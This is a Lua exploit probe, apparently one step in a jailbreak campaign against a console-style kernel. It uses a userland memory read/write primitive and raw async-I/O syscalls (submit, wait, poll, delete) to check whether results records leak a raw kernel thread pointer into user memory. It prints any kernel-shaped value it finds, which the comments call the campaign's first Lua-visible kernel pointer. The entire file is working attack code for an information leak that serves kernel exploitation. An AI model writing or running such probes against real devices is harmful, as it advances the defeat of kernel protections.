-- CRASH_CLASS: LOW
-- PROBE p894: aio results-record dynamic close-out (companion to
-- docs/SYSCALLS_REVIEW_20261204.md)
--
-- prior art:
--   460a (460a_aio_wait 14.10): 663 wait works, rv=0, states dword only —
--        the +8/+0x10 qwords were never read
--   SYSCALLS/LEAKS.md finding: 662/663/664 copy [[child+0x18]] (job->td,
--        raw kernel ptr) into user results[i]+0x08 and the obfuscated
--        token (aiocb>>4)^aiocb into +0x10, 24-byte record per id
--   SYSCALLS_REVIEW_20261204: the copy is gated by FUN_80d2f940, a
--        config-enum predicate read off 0xffffffff81b1be0c, baked
--        initial value 1 -> gate OFF on the shipped image
--
-- This probe closes the gate question dynamically: submit ONE real
-- request via 669 cmd=1 (/dev/zero), wait via 663, delete via 662, each
-- into a 24-byte-per-id results array, then dump each record as three
-- qwords and classify: kernel-shaped (h >= 0xffff8000) vs zero vs
-- userland-shaped. Expectation per the static read: ZERO at +0x08.
-- A nonzero +0x08 falsifies the gate review and hands the first
-- Lua-visible kernel pointer of the campaign.
--
-- 14.22/14.23 shape differences: 662's delete path on 14.23 narg=3
-- confirmed working in 65l. The record stride is id-indexed; one id is
-- enough.

print("=== PROBE p894: aio results-record dump ===")
print("")

local function to_num(v)
    if type(v) == "table" and v.tonumber then return v:tonumber() end
    return tonumber(v) or 0
end
local function make_syscall(num)
    local t = {}
    for k, v in pairs(syscall.pipe) do t[k] = v end
    t.syscall_no = num
    setmetatable(t, getmetatable(syscall.pipe))
    return t
end
local function sgn(v)
    if type(v) ~= "table" or not v.h then
        local n = tonumber(v) or 0
        if n < 0 then return -1 end
        return n
    end
    local h = tonumber(v.h) or 0
    local l = tonumber(v.l) or 0
    if h == -1 or h == 0xFFFFFFFF then
        if l == -1 or (l % 4294967296) == 0xFFFFFFFF then return -1 end
    end
    if h ~= 0 then return nil end
    return l
end
local function hilo(v)
    if type(v) == "table" and v.h then return tonumber(v.h) or 0, tonumber(v.l) or 0 end
    return 0, to_num(v)
end
local function fmt_q(v)
    local h, l = hilo(v)
    return string.format("0x%08X_%08X", h, l)
end
local function is_kptr(v)
    local h, l = hilo(v)
    return h >= 0xFFFF8000 and not (h == 0xFFFFFFFF and (l == 0 or l == 0xFFFFFFFF))
end

local rd  = function(a) local ok, v = pcall(function() return memory.read_qword(uint64(a)) end); return ok and v or nil end
local rwq = function(a, v) pcall(function() memory.write_qword(uint64(a), uint64(v)) end) end
local rwd = function(a) local ok, v = pcall(function() return memory.read_dword(uint64(a)) end); return ok and to_num(v) or 0 end
local rww = function(a, v) pcall(function() memory.write_dword(uint64(a), uint64(v)) end) end

local sc_open   = make_syscall(5)
local sc_close  = make_syscall(6)
local sc_mmap   = make_syscall(477)
local sc_unmap  = make_syscall(0x0b) -- not used; declared for shape clarity
local AIO_SUB   = make_syscall(669)
local AIO_WAIT  = make_syscall(663)
local AIO_POLL  = make_syscall(664)
local AIO_DEL   = make_syscall(662)

local function put_path(s)
    local b = memory.alloc(#s + 1)
    for i = 1, #s do memory.write_byte(b + i - 1, s:byte(i)) end
    memory.write_byte(b + #s, 0)
    return b
end

local PAGE = 0x4000
local page = to_num(sc_mmap(uint64(0), uint64(PAGE), uint64(3), uint64(0x1002), uint64(0xFFFFFFFF), uint64(0)))
if page <= 0 or page >= 0x800000000000 then print("[p894] mmap failed"); return end
local REQ     = page + 0x000   -- 0x28 descriptor
local IDS     = page + 0x100
local STATES  = page + 0x200   -- 24 bytes per id (fresh expectation)
local TMO     = page + 0x300
local DATA    = page + 0x400
local RESULT  = page + 0x500   -- result word slot (0x28 record end pointer)
for i = 0, PAGE - 1, 8 do rwq(page + i, uint64(0)) end

-- poison STATES with a sentinel so we can see what the handler WRITES
local SENT = uint64(0, 0x53454E54)  -- 0x53454E54
for i = 0, 0x17, 8 do rwq(STATES + i, SENT) end

local function descriptor(fd, nbytes, data, result)
    for i = 0, 0x27, 8 do rwq(REQ + i, uint64(0)) end
    rwq(REQ + 0x00, uint64(0))
    rwq(REQ + 0x08, uint64(nbytes))
    rwq(REQ + 0x10, uint64(data))
    rwq(REQ + 0x18, uint64(result))
    rww(REQ + 0x20, fd)
end

local zero = sgn(sc_open(uint64(put_path("/dev/zero")), uint64(2), uint64(0), uint64(0), uint64(0), uint64(0)))
print("[p894] /dev/zero fd = " .. tostring(zero))
if not zero or zero <= 0 then print("[p894] no fd, abort"); return end

-- submit ONE request: (count=1, reqs=REQ, reqcount=1, class=1, ids=IDS)
descriptor(zero, 16, DATA, RESULT)
rwq(IDS, uint64(0))
local rv1 = sgn(AIO_SUB(uint64(1), uint64(REQ), uint64(1), uint64(1), uint64(IDS), uint64(0)))
local id1 = rwd(IDS)
print(string.format("[p894] 669 submit rv=%s id=0x%X result=0x%X", tostring(rv1), id1, rwd(RESULT)))

-- WAIT (663): arg layout (ids, count, states, mode, timeout*, 0)
-- states = 24-byte record buffer, mode<3, timeout = 4-byte slot
rww(TMO, 1000)
rv1 = sgn(AIO_WAIT(uint64(IDS), uint64(1), uint64(STATES), uint64(0), uint64(TMO), uint64(0)))
local q0 = rd(STATES)
local q1 = rd(STATES + 8)
local q2 = rd(STATES + 0x10)
print(string.format("[p894] 663 wait rv=%s : rec @+0x00 %s | +0x08 %s | +0x10 %s",
    tostring(rv1), fmt_q(q0 or 0), fmt_q(q1 or 0), fmt_q(q2 or 0)))
if is_kptr(q1) then
    print("[p894] *** KERNEL-SHAPED QWORD at +0x08 (663) — gate review FALSIFIED ★")
end

-- POLL (664): (ids, count, outstates) — fresh sentinel then readback
for i = 0, 0x17, 8 do rwq(STATES + i, SENT) end
local rvp = sgn(AIO_POLL(uint64(IDS), uint64(1), uint64(STATES), uint64(0), uint64(0), uint64(0)))
q0 = rd(STATES); q1 = rd(STATES + 8); q2 = rd(STATES + 0x10)
print(string.format("[p894] 664 poll rv=%s : rec @+0x00 %s | +0x08 %s | +0x10 %s",
    tostring(rvp), fmt_q(q0 or 0), fmt_q(q1 or 0), fmt_q(q2 or 0)))
if is_kptr(q1) then
    print("[p894] *** KERNEL-SHAPED QWORD at +0x08 (664) — gate review FALSIFIED ★")
end

-- DELETE (662): the audit's strongest claim is here — record stride down
-- across the frees. use a fresh 24-byte buffer
for i = 0, 0x17, 8 do rwq(STATES + i, SENT) end
rv1 = sgn(AIO_DEL(uint64(IDS), uint64(1), uint64(STATES), uint64(0), uint64(0), uint64(0)))
q0 = rd(STATES); q1 = rd(STATES + 8); q2 = rd(STATES + 0x10)
print(string.format("[p894] 662 delete rv=%s : rec @+0x00 %s | +0x08 %s | +0x10 %s",
    tostring(rv1), fmt_q(q0 or 0), fmt_q(q1 or 0), fmt_q(q2 or 0)))
if is_kptr(q1) then
    print("[p894] *** KERNEL-SHAPED QWORD at +0x08 (662) — gate review FALSIFIED ★")
end

-- second id: submit a pending request (socketpair nobody writes), poll it,
-- then cancel (666) and re-dump — cancel also touches children
local sc_sockpair = make_syscall(135)
local fds = page + 0x600
rwq(fds, uint64(0))
local sp = sgn(sc_sockpair(uint64(1), uint64(1), uint64(0), uint64(fds), uint64(0), uint64(0)))
local fa, fb = rwd(fds), rwd(fds + 4)
print(string.format("[p894] socketpair rv=%s read=%d write=%d", tostring(sp), fa, fb))
if sp == 0 and fa and fa > 0 and fa < 0x100000 then
    descriptor(fa, 16, DATA, RESULT)
    rwq(IDS, uint64(0))
    local rv2 = sgn(AIO_SUB(uint64(1), uint64(REQ), uint64(1), uint64(1), uint64(IDS), uint64(0)))
    local id2 = rwd(IDS)
    print(string.format("[p894] 669 pending submit rv=%s id=0x%X", tostring(rv2), id2))
    if rv2 == 0 and id2 and id2 ~= 0 then
        for i = 0, 0x17, 8 do rwq(STATES + i, SENT) end
        local rvp2 = sgn(AIO_POLL(uint64(IDS), uint64(1), uint64(STATES), uint64(0), uint64(0), uint64(0)))
        q0 = rd(STATES); q1 = rd(STATES + 8); q2 = rd(STATES + 0x10)
        print(string.format("[p894] 664 poll(pending) rv=%s : rec @+0x00 %s | +0x08 %s | +0x10 %s",
            tostring(rvp2), fmt_q(q0 or 0), fmt_q(q1 or 0), fmt_q(q2 or 0)))
        if is_kptr(q1) then
            print("[p894] *** KERNEL-SHAPED QWORD at +0x08 (664 pending) — gate review FALSIFIED ★")
        end
        -- cleanup: delete the pending id
        rvp2 = sgn(AIO_DEL(uint64(IDS), uint64(1), uint64(STATES), uint64(0), uint64(0), uint64(0)))
        print(string.format("[p894] 662 delete(pending) rv=%s : rec @+0x00 %s | +0x08 %s | +0x10 %s",
            tostring(rvp2), fmt_q(q0 or 0), fmt_q(q1 or 0), fmt_q(q2 or 0)))
        if is_kptr(q1) then
            print("[p894] *** KERNEL-SHAPED QWORD at +0x08 (662 pending) — gate review FALSIFIED ★")
        end
    end
    pcall(function() sc_close(uint64(0), uint64(fa), uint64(0), uint64(0), uint64(0), uint64(0)) end)
    pcall(function() sc_close(uint64(0), uint64(fb), uint64(0), uint64(0), uint64(0), uint64(0)) end)
end

pcall(function() sc_close(uint64(0), uint64(zero), uint64(0), uint64(0), uint64(0), uint64(0)) end)

print("")
print("=== p894 COMPLETE ===")
